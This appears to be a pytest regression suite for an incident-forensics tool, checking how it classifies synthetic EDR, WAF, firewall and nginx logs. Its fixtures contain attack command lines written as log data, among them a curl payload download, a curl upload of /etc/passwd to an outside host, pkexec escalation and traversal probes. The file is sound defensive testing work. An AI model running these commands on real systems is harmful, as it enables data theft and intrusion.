"""Iteration 2 regression suite: frozen INC-838B benchmark + 23 isolated analytical scenarios."""

from __future__ import annotations

import os
import tempfile
from pathlib import Path
from typing import Dict, List, Tuple

from fastapi.testclient import TestClient

import backend.app as app_module
from backend.engine.models import ComplianceSummary, ForensicGraph, KillChainStage
from backend.engine.ttp_mapper import explain_ttp, map_ttp

app = app_module.app

FIXTURE_DIR = Path(__file__).parent / "fixtures" / "inc838b"


def _ingest_streams(streams: List[Tuple[str, str]]) -> Tuple[ForensicGraph, ComplianceSummary]:
    """Upload in-memory (filename, content) tuples via API and return typed graph + compliance."""
    with tempfile.TemporaryDirectory() as tmp:
        os.environ["WITCHER_DB_PATH"] = str(Path(tmp) / "reg_case.db")
        app_module.STORE = None
        try:
            with TestClient(app) as client:
                files = [
                    ("files", (name, content.encode("utf-8"), "text/plain"))
                    for name, content in streams
                ]
                r = client.post("/api/collect/logs-upload", data={"host": "auto"}, files=files)
                assert r.status_code == 200, r.text
                g_json = r.json()
                c_json = client.get(f"/api/cases/{g_json['case_id']}/compliance").json()
                return ForensicGraph(**g_json), ComplianceSummary(**c_json)
        finally:
            os.environ.pop("WITCHER_DB_PATH", None)
            app_module.STORE = None


def _edr_header() -> str:
    return "# Fields: timestamp host event_type user pid ppid process command_line details"


def _waf_header() -> str:
    return "# Fields: timestamp host client_ip method uri status action rule_id details"


def _fw_header() -> str:
    return "# Fields: timestamp action proto src_ip:src_port dst_ip:dst_port host rule details"


def test_inc838b_frozen_benchmark_end_to_end():
    """Frozen INC-838B evidence must pass all P0/P1/P2 analytical & reporting invariants."""
    with tempfile.TemporaryDirectory() as tmp:
        os.environ["WITCHER_DB_PATH"] = str(Path(tmp) / "inc838b_reg.db")
        app_module.STORE = None
        try:
            with TestClient(app) as client:
                files = [
                    ("files", (name, (FIXTURE_DIR / name).read_bytes(), "text/plain"))
                    for name in ("edr.log", "waf.log", "firewall.log")
                ]
                r = client.post("/api/collect/logs-upload", data={"host": "auto"}, files=files)
                assert r.status_code == 200
                g = r.json()
                nodes_by_id = {n["id"]: n for n in g["nodes"]}
                signal_nodes = [n for n in g["nodes"] if not n["is_noise"]]

                # P0: No T1055, no Exfiltration, no Persistence, no Port Scan T1046
                for n in signal_nodes:
                    assert "T1055" not in n["ttp"]["mitre"], f"False T1055 on {n['id']}"
                    assert n["stage"] not in ("Exfiltration", "Persistence"), f"False {n['stage']} on {n['id']}"
                    assert "T1046" not in n["ttp"]["mitre"]

                # P0: Observed Linux process tree 1102 -> 2210 -> {3301, 3303}
                assert "sysmon:web-01:pid:2210" in nodes_by_id
                assert nodes_by_id["sysmon:web-01:pid:2210"]["is_context_ancestor"] is True
                assert any(
                    e["source"] == "sysmon:web-01:pid:2210" and e["target"].endswith(":3301")
                    for e in g["edges"]
                )
                assert any(
                    e["source"] == "sysmon:web-01:pid:2210" and e["target"].endswith(":3303")
                    for e in g["edges"]
                )
                # FILE 3304 is linked to PPID 3301 via direct_ppid; any 3303->file link is explicitly heuristic_path_match
                assert any(
                    e["source"].endswith(":3301") and e["target"].endswith(".audit-check") and e["label"] == "CHILD_FILE_EVENT"
                    for e in g["edges"]
                )
                for e in g["edges"]:
                    if e["source"].endswith(":3303") and e["target"].endswith(".audit-check"):
                        assert e.get("confidence") == "heuristic_path_match"

                # P0: WAF bypass is marked unverified & never claims rule mode switched
                waf_bypass = next(n for n in signal_nodes if n["id"].startswith("wafbypass:"))
                assert waf_bypass["epistemic_status"] == "unverified"
                assert "switched" not in waf_bypass["ai_rationale"].lower()

                # P0: .session-note does not get T1105 without download/upload evidence
                sess = nodes_by_id["sysfile:web-01:.session-note"]
                assert "T1105" not in sess["ttp"]["mitre"]
                assert "NO_ARTIFACT_HASH" in sess["badges"]
                assert "INVALID_HASH_LEN" in nodes_by_id["sysfile:web-01:.audit-check"]["badges"]

                # P0: Scope gaps & accounting populated
                assert len(g["scope_gaps"]) >= 2
                assert g["accounting"]["signal_nodes"] == len(signal_nodes)

                # P1: GRC counters are disjoint and reproducible
                comp = client.get(f"/api/cases/{g['case_id']}/compliance").json()
                assert (
                    comp["comply_count"]
                    + comp["gap_count"]
                    + comp["action_needed_count"]
                    + comp["pending_verification_count"]
                    + comp["not_assessed_count"]
                    == comp["applicable_count"]
                )
                ctrls = {c["control_id"]: c for c in comp["controls"]}
                assert ctrls["OJK POJK-11"]["status"] == "Comply"
                assert ctrls["NIST SI-4"]["status"] == "Pending Verification"
                assert ctrls["PCI-DSS 7.2"]["status"] == "Pending Verification"
                assert ctrls["NIST AC-6"]["status"] == "Not Assessed"

                # P2: Deterministic report seal & zero em-dash & Observed Event Span
                rep1 = client.post(f"/api/cases/{g['case_id']}/report", json={"tlp": "TLP:CLEAR"}).json()
                rep2 = client.post(f"/api/cases/{g['case_id']}/report", json={"tlp": "TLP:CLEAR"}).json()
                assert "\u2014" not in rep1["markdown"]
                assert "\u2014" not in rep1["html"]
                assert "Observed Event Span" in rep1["markdown"]
                assert "Observed Span:" in rep1["html"]
                assert "Pending Verification" in rep1["html"]
                assert "Not Observed Within Scope" in rep1["html"]
                # Extract seal from markdown
                seal1 = next(ln for ln in rep1["markdown"].splitlines() if "Report Seal" in ln)
                seal2 = next(ln for ln in rep2["markdown"].splitlines() if "Report Seal" in ln)
                assert seal1 == seal2
        finally:
            os.environ.pop("WITCHER_DB_PATH", None)
            app_module.STORE = None


def test_scenario_01_payload_download_without_exfiltration():
    edr = "\n".join([
        _edr_header(),
        "2026-12-23T09:03:20+07:00 web-01 PROCESS www-data 3303 2210 /usr/bin/curl curl -fsS http://198.51.100.77:8080/audit-check -o /tmp/.audit-check payload_dl",
    ])
    fw = "\n".join([
        _fw_header(),
        "2026-12-23T09:03:20+07:00 ALLOW TCP 10.10.20.15:43122 198.51.100.77:8080 web-01 egress_http allowed",
    ])
    g, _ = _ingest_streams([("edr.log", edr), ("firewall.log", fw)])
    sigs = [n for n in g.nodes if not n.is_noise]
    assert not any(n.stage.value == "Exfiltration" for n in sigs)
    assert any("T1105" in n.ttp.mitre for n in sigs)
    assert all("T1041" not in n.ttp.mitre for n in sigs)


def test_scenario_02_outbound_connection_without_exfil_proof():
    fw = "\n".join([
        _fw_header(),
        "2026-12-23T09:03:20+07:00 ALLOW TCP 10.10.20.15:43122 198.51.100.77:8080 web-01 egress_http allowed",
    ])
    g, _ = _ingest_streams([("firewall.log", fw)])
    sigs = [n for n in g.nodes if not n.is_noise]
    assert not any(n.stage.value == "Exfiltration" for n in sigs)
    assert all("T1041" not in n.ttp.mitre for n in sigs)


def test_scenario_03_blocked_outbound_connection():
    fw = "\n".join([
        _fw_header(),
        "2026-12-23T09:03:30+07:00 DENY TCP 10.10.20.15:43130 192.0.2.90:4444 web-01 c2_block denied",
    ])
    g, _ = _ingest_streams([("firewall.log", fw)])
    blk = next(n for n in g.nodes if "192.0.2.90" in n.label)
    assert blk.outcome == "blocked"
    assert "T1041" not in blk.ttp.mitre


def test_scenario_04_confirmed_data_upload_with_transfer_evidence():
    edr = "\n".join([
        _edr_header(),
        "2026-12-23T09:04:10+07:00 web-01 PROCESS www-data 4100 2210 /usr/bin/curl curl -F file=@/etc/passwd http://203.0.113.77:8080/upload exfil",
    ])
    fw = "\n".join([
        _fw_header(),
        "2026-12-23T09:04:10+07:00 ALLOW TCP 10.10.20.15:44000 203.0.113.77:8080 web-01 egress_http allowed",
    ])
    g, _ = _ingest_streams([("edr.log", edr), ("firewall.log", fw)])
    sigs = [n for n in g.nodes if not n.is_noise]
    assert any(n.stage.value == "Exfiltration" for n in sigs)
    assert any("T1041" in n.ttp.mitre for n in sigs)


def test_scenario_05_single_denied_ssh_not_port_scan():
    fw = "\n".join([
        _fw_header(),
        "2026-12-23T09:01:05+07:00 DENY TCP 198.51.100.77:50401 10.10.20.15:22 web-01 ssh_deny blocked",
    ])
    g, _ = _ingest_streams([("firewall.log", fw)])
    sigs = [n for n in g.nodes if not n.is_noise]
    assert not any("T1046" in n.ttp.mitre or "Port Scan" in n.label for n in sigs)


def test_scenario_06_multi_port_reconnaissance_classified_as_scan():
    fw = "\n".join([
        _fw_header(),
        "2026-12-23T09:01:01+07:00 DENY TCP 198.51.100.77:50401 10.10.20.15:22 web-01 deny blocked",
        "2026-12-23T09:01:02+07:00 DENY TCP 198.51.100.77:50402 10.10.20.15:23 web-01 deny blocked",
        "2026-12-23T09:01:03+07:00 DENY TCP 198.51.100.77:50403 10.10.20.15:80 web-01 deny blocked",
        "2026-12-23T09:01:04+07:00 DENY TCP 198.51.100.77:50404 10.10.20.15:443 web-01 deny blocked",
        "2026-12-23T09:01:05+07:00 DENY TCP 198.51.100.77:50405 10.10.20.15:3306 web-01 deny blocked",
    ])
    g, _ = _ingest_streams([("firewall.log", fw)])
    sigs = [n for n in g.nodes if not n.is_noise]
    assert any("T1046" in n.ttp.mitre for n in sigs)


def test_scenario_07_waf_block_then_detect_without_config_change_claim():
    waf = "\n".join([
        _waf_header(),
        "2026-12-23T09:03:12+07:00 web-01 198.51.100.77 POST /tools/convert 403 BLOCK 932100 RCE command injection attempt",
        "2026-12-23T09:03:16+07:00 web-01 198.51.100.77 POST /tools/convert 200 DETECT 932100 RCE command injection attempt",
    ])
    g, _ = _ingest_streams([("waf.log", waf)])
    wb = next(n for n in g.nodes if n.id.startswith("wafbypass:"))
    assert wb.epistemic_status == "unverified"
    assert "switched" not in wb.ai_rationale.lower()


def test_scenario_08_waf_action_and_status_preserved_separately():
    waf = "\n".join([
        _waf_header(),
        "2026-12-23T09:03:12+07:00 web-01 198.51.100.77 POST /tools/convert 403 BLOCK 932100 RCE command injection",
        "2026-12-23T09:03:16+07:00 web-01 198.51.100.77 POST /tools/convert 200 DETECT 932100 RCE command injection",
    ])
    g, _ = _ingest_streams([("waf.log", waf)])
    blk = next(n for n in g.nodes if n.id.startswith("wafblk:"))
    det = next(n for n in g.nodes if n.id.startswith("wafbypass:"))
    assert blk.outcome == "blocked"
    assert "WAF_BLOCK" in blk.badges
    assert "DETECT" in det.label and "HTTP 200" in det.ai_rationale


def test_scenario_09_process_tree_pid_ppid_siblings():
    edr = "\n".join([
        _edr_header(),
        "2026-12-23T09:00:02+07:00 web-01 PROCESS root 1102 1 /usr/sbin/nginx nginx worker",
        "2026-12-23T09:00:03+07:00 web-01 PROCESS www-data 2210 1102 /usr/sbin/php-fpm php-fpm pool",
        "2026-12-23T09:03:17+07:00 web-01 PROCESS www-data 3301 2210 /bin/sh sh -c id uid=33(www-data)",
        "2026-12-23T09:03:20+07:00 web-01 PROCESS www-data 3303 2210 /usr/bin/curl curl -fsS http://198.51.100.77:8080/a -o /tmp/.a dl",
    ])
    g, _ = _ingest_streams([("edr.log", edr)])
    assert any(e.source.endswith(":2210") and e.target.endswith(":3301") for e in g.edges)
    assert any(e.source.endswith(":2210") and e.target.endswith(":3303") for e in g.edges)
    assert not any(e.source.endswith(":3301") and e.target.endswith(":3303") for e in g.edges)


def test_scenario_10_file_creation_keeps_separate_pid_attribution():
    edr = "\n".join([
        _edr_header(),
        "2026-12-23T09:03:17+07:00 web-01 PROCESS www-data 3301 2210 /bin/sh sh -c id uid=33(www-data)",
        "2026-12-23T09:03:20+07:00 web-01 PROCESS www-data 3303 2210 /usr/bin/curl curl -fsS http://198.51.100.77:8080/a -o /tmp/.audit-check dl",
        "2026-12-23T09:03:20+07:00 web-01 FILE www-data 3304 3301 /tmp/.audit-check file_create path=/tmp/.audit-check sha256=deadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeef",
    ])
    g, _ = _ingest_streams([("edr.log", edr)])
    assert any(e.source.endswith(":3301") and e.target.endswith(".audit-check") and e.label == "CHILD_FILE_EVENT" for e in g.edges)
    for e in g.edges:
        if e.source.endswith(":3303") and e.target.endswith(".audit-check"):
            assert e.confidence == "heuristic_path_match"


def test_scenario_11_temp_file_and_cron_daemon_without_persistence():
    edr = "\n".join([
        _edr_header(),
        "2026-12-23T09:02:10+07:00 web-01 PROCESS root 120 1 /usr/sbin/cron /usr/sbin/cron -f daemon",
        "2026-12-23T09:03:20+07:00 web-01 FILE www-data 3304 3301 /tmp/.session-note file_create path=/tmp/.session-note",
    ])
    g, _ = _ingest_streams([("edr.log", edr)])
    sigs = [n for n in g.nodes if not n.is_noise]
    assert not any(n.stage.value == "Persistence" for n in sigs)


def test_scenario_12_actual_systemd_or_cron_persistence():
    import json as _json
    waf = "\n".join([
        _waf_header(),
        "2026-12-23T09:03:16+07:00 web-01 198.51.100.77 POST /tools/convert 200 DETECT 932100 RCE command injection",
    ])
    sysmon = "\n".join([
        _json.dumps({"EventID": 1, "EventType": "ProcessCreate", "UtcTime": "2026-12-23T09:03:17+07:00", "Computer": "web-01", "User": "www-data", "ProcessId": 3301, "ParentProcessId": 2210, "Image": "/bin/sh", "CommandLine": "sh -c id"}),
        _json.dumps({"EventID": 11, "EventType": "FileCreate", "UtcTime": "2026-12-23T09:04:00+07:00", "Computer": "web-01", "User": "root", "ProcessId": 4201, "Image": "/usr/bin/bash", "TargetFilename": "/etc/systemd/system/helper.service"}),
    ])
    g, _ = _ingest_streams([("waf.log", waf), ("sysmon.jsonl", sysmon)])
    sigs = [n for n in g.nodes if not n.is_noise]
    assert any(n.stage.value == "Persistence" for n in sigs)


def test_scenario_13_shell_execution_without_process_injection():
    ttp = map_ttp(KillChainStage.INITIAL_ACCESS, "WAF DETECT POST /tools/convert CRS 932100 OS Command Injection (HTTP 200)")
    assert "T1055" not in ttp.mitre
    assert "T1190" in ttp.mitre
    assert explain_ttp(["T1055"])


def test_scenario_14_actual_process_injection_evidence():
    ttp = map_ttp(KillChainStage.PRIVILEGE_ESCALATION, "ptrace_inject into sshd Detected process_injection via ptrace_poke")
    assert "T1055" in ttp.mitre


def test_scenario_15_missing_telemetry_explicitly_reported():
    g, _ = _ingest_streams([
        ("edr.log", (FIXTURE_DIR / "edr.log").read_text()),
        ("waf.log", (FIXTURE_DIR / "waf.log").read_text()),
        ("firewall.log", (FIXTURE_DIR / "firewall.log").read_text()),
    ])
    assert len(g.scope_gaps) >= 2
    assert any(
        "body" in str(sg.get("detail", "")).lower() or "byte" in str(sg.get("detail", "")).lower()
        for sg in g.scope_gaps
    )


def test_scenario_16_conflicting_evidence_preserved_not_hidden():
    waf = "\n".join([
        _waf_header(),
        "2026-12-23T09:03:12+07:00 web-01 198.51.100.77 POST /tools/convert 403 BLOCK 932100 RCE command injection",
        "2026-12-23T09:03:16+07:00 web-01 198.51.100.77 POST /tools/convert 200 DETECT 932100 RCE command injection",
    ])
    g, _ = _ingest_streams([("waf.log", waf)])
    sigs = [n for n in g.nodes if not n.is_noise]
    assert any(n.outcome == "blocked" for n in g.nodes)
    assert any(n.epistemic_status == "unverified" for n in sigs)


def test_scenario_17_signal_accounting_reproducible():
    g, _ = _ingest_streams([
        ("edr.log", (FIXTURE_DIR / "edr.log").read_text()),
        ("waf.log", (FIXTURE_DIR / "waf.log").read_text()),
        ("firewall.log", (FIXTURE_DIR / "firewall.log").read_text()),
    ])
    sigs = [n for n in g.nodes if not n.is_noise]
    assert g.accounting["signal_nodes"] == len(sigs)
    assert g.accounting["distinct_source_lines_in_signals"] <= sum(len(n.evidence) for n in sigs)


def test_scenario_18_timezone_normalization_consistent_utc():
    edr = "\n".join([
        _edr_header(),
        "2026-12-23T09:03:17+07:00 web-01 PROCESS www-data 3301 2210 /bin/sh sh -c id uid=33(www-data)",
    ])
    g, _ = _ingest_streams([("edr.log", edr)])
    assert g.timeline
    assert all(ev.timestamp.endswith("Z") for ev in g.timeline)
    assert g.timeline[0].timestamp.startswith("2026-12-23T02:03:17")


def test_scenario_19_missing_or_short_artifact_hashes_flagged_cleanly():
    g, comp = _ingest_streams([("edr.log", (FIXTURE_DIR / "edr.log").read_text())])
    nodes_by_id = {n.id: n for n in g.nodes}
    assert "INVALID_HASH_LEN" in nodes_by_id["sysfile:web-01:.audit-check"].badges
    assert "NO_ARTIFACT_HASH" in nodes_by_id["sysfile:web-01:.session-note"].badges
    pojk = next(c for c in comp.controls if c.control_id == "OJK POJK-11")
    assert pojk.status.value == "Comply"
    assert "non-64-hex" in pojk.detail


def test_scenario_20_valid_complete_sha256_manifest_passes_cleanly():
    edr = "\n".join([
        _edr_header(),
        "2026-12-23T09:03:20+07:00 web-01 FILE www-data 3304 3301 /tmp/.ok file_create path=/tmp/.ok sha256=" + ("a" * 64),
    ])
    g, comp = _ingest_streams([("edr.log", edr)])
    pojk = next(c for c in comp.controls if c.control_id == "OJK POJK-11")
    assert pojk.status.value == "Comply"
    assert "non-64-hex" not in pojk.detail


def test_scenario_21_insufficient_evidence_for_grc():
    g, comp = _ingest_streams([("waf.log", (FIXTURE_DIR / "waf.log").read_text())])
    ctrls = {c.control_id: c for c in comp.controls}
    assert ctrls["NIST AC-6"].status.value == "Not Assessed"
    assert ctrls["NIST SI-4"].status.value == "Pending Verification"
    assert ctrls["NIST SI-4"].missing_evidence


def test_scenario_22_demonstrated_control_failure_gap_found():
    edr = "\n".join([
        _edr_header(),
        "2026-12-23T09:05:00+07:00 web-01 PROCESS root 5100 3301 /usr/bin/pkexec pkexec --user root id uid=0(root)",
    ])
    g, comp = _ingest_streams([("edr.log", edr)])
    ac6 = next(c for c in comp.controls if c.control_id == "NIST AC-6")
    assert ac6.status.value == "Gap Found"


def test_scenario_23_verified_comply_and_counter_consistency():
    g, comp = _ingest_streams([
        ("edr.log", (FIXTURE_DIR / "edr.log").read_text()),
        ("waf.log", (FIXTURE_DIR / "waf.log").read_text()),
        ("firewall.log", (FIXTURE_DIR / "firewall.log").read_text()),
    ])
    assert (
        comp.comply_count
        + comp.gap_count
        + comp.action_needed_count
        + comp.pending_verification_count
        + comp.not_assessed_count
        == comp.applicable_count
    )
    assert comp.assessed_count == comp.comply_count + comp.gap_count
    assert comp.total_controls == comp.applicable_count + comp.not_applicable_count


def test_ecs_jsonl_blocked_waf_probes_and_admin_bastion_distinguished():
    """ECS-like JSONL (edr.jsonl, firewall.jsonl, waf.jsonl) must detect host, surface blocked WAF probes, and not fabricate compromise."""
    import json as _json
    edr_j = "\n".join([
        _json.dumps({"@timestamp": "2026-12-25T07:50:05Z", "host": {"hostname": "web-02"}, "event": {"dataset": "edr", "category": ["process"]}, "user": {"name": "www-data"}, "process": {"pid": 944, "parent": {"pid": 930}, "executable": "/usr/bin/php-fpm8.3", "command_line": "php-fpm: pool www"}}),
        _json.dumps({"@timestamp": "2026-12-25T08:05:01Z", "host": {"hostname": "web-02"}, "event": {"dataset": "edr", "category": ["authentication"], "action": "user_login"}, "user": {"name": "opsadmin"}, "source": {"ip": "192.0.2.25"}, "authentication": {"method": "publickey", "result": "success"}, "process": {"pid": 1200}}),
    ])
    fw_j = "\n".join([
        _json.dumps({"@timestamp": "2026-12-25T08:02:10Z", "host": {"hostname": "web-02"}, "event": {"dataset": "firewall", "action": "connection_allowed"}, "source": {"ip": "203.0.113.77", "port": 52011}, "destination": {"ip": "10.20.30.10", "port": 443}, "network": {"transport": "tcp"}, "rule": {"name": "HTTPS_PUBLIC"}}),
    ])
    waf_j = "\n".join([
        _json.dumps({"@timestamp": "2026-12-25T08:02:10Z", "host": {"hostname": "web-02"}, "event": {"dataset": "waf"}, "client": {"ip": "203.0.113.77"}, "http": {"request": {"method": "GET"}, "response": {"status_code": 403}}, "url": {"path": "/products", "query": "id=1%27"}, "waf": {"action": "BLOCK"}, "rule": {"id": "942100", "name": "SQL Injection Attack Detected"}}),
        _json.dumps({"@timestamp": "2026-12-25T08:02:13Z", "host": {"hostname": "web-02"}, "event": {"dataset": "waf"}, "client": {"ip": "203.0.113.77"}, "http": {"request": {"method": "GET"}, "response": {"status_code": 403}}, "url": {"path": "/search", "query": "q=UNION"}, "waf": {"action": "BLOCK"}, "rule": {"id": "942110", "name": "SQL Injection Attack Detected"}}),
    ])
    g, _ = _ingest_streams([("edr.jsonl", edr_j), ("firewall.jsonl", fw_j), ("waf.jsonl", waf_j)])
    assert "web-02" in g.target_hosts
    sigs = [n for n in g.nodes if not n.is_noise]
    assert any(n.id == "ip:203.0.113.77" and n.outcome == "blocked" for n in sigs)
    assert any(n.id == "wafblk:web-02:203.0.113.77" and n.outcome == "blocked" for n in sigs)
    assert not any(n.stage.value in ("Post-Exploit", "Privilege Escalation", "Persistence", "Exfiltration") for n in sigs)


def test_nginx_access_and_error_log_probes_surfaced_without_false_compromise():
    """Nginx access.log + native error.log with 4xx/404 recon probes must surface blocked recon nodes without fabricating compromise."""
    acc = "\n".join([
        '198.51.100.21 - - [25/Dec/2026:08:00:01 +0000] "GET / HTTP/1.1" 200 612 "-" "Mozilla/5.0"',
        '203.0.113.66 - - [25/Dec/2026:08:01:15 +0000] "GET /.env HTTP/1.1" 404 153 "-" "SimpleBot/1.0"',
        '203.0.113.66 - - [25/Dec/2026:08:01:17 +0000] "GET /wp-login.php HTTP/1.1" 404 153 "-" "SimpleBot/1.0"',
        '203.0.113.66 - - [25/Dec/2026:08:01:20 +0000] "GET /admin HTTP/1.1" 403 162 "-" "SimpleBot/1.0"',
        '203.0.113.66 - - [25/Dec/2026:08:04:01 +0000] "GET /../../../../etc/passwd HTTP/1.1" 400 166 "-" "SimpleBot/1.0"',
    ])
    err = "\n".join([
        '2026/12/25 08:09:44 [error] 1420#1420: *910 open() "/var/www/html/.git/config" failed (2: No such file or directory), client: 203.0.113.66, server: shop.example.test, request: "GET /.git/config HTTP/1.1", host: "shop.example.test"',
    ])
    g, _ = _ingest_streams([("access.log", acc), ("error.log", err)])
    sigs = [n for n in g.nodes if not n.is_noise]
    assert any(n.id == "ip:203.0.113.66" and n.outcome == "blocked" for n in sigs)
    assert any(n.id.startswith("probes:") and n.attempt_count == 5 and n.outcome == "blocked" for n in sigs)
    assert not any(n.stage.value in ("Post-Exploit", "Privilege Escalation", "Persistence", "Exfiltration") for n in sigs)
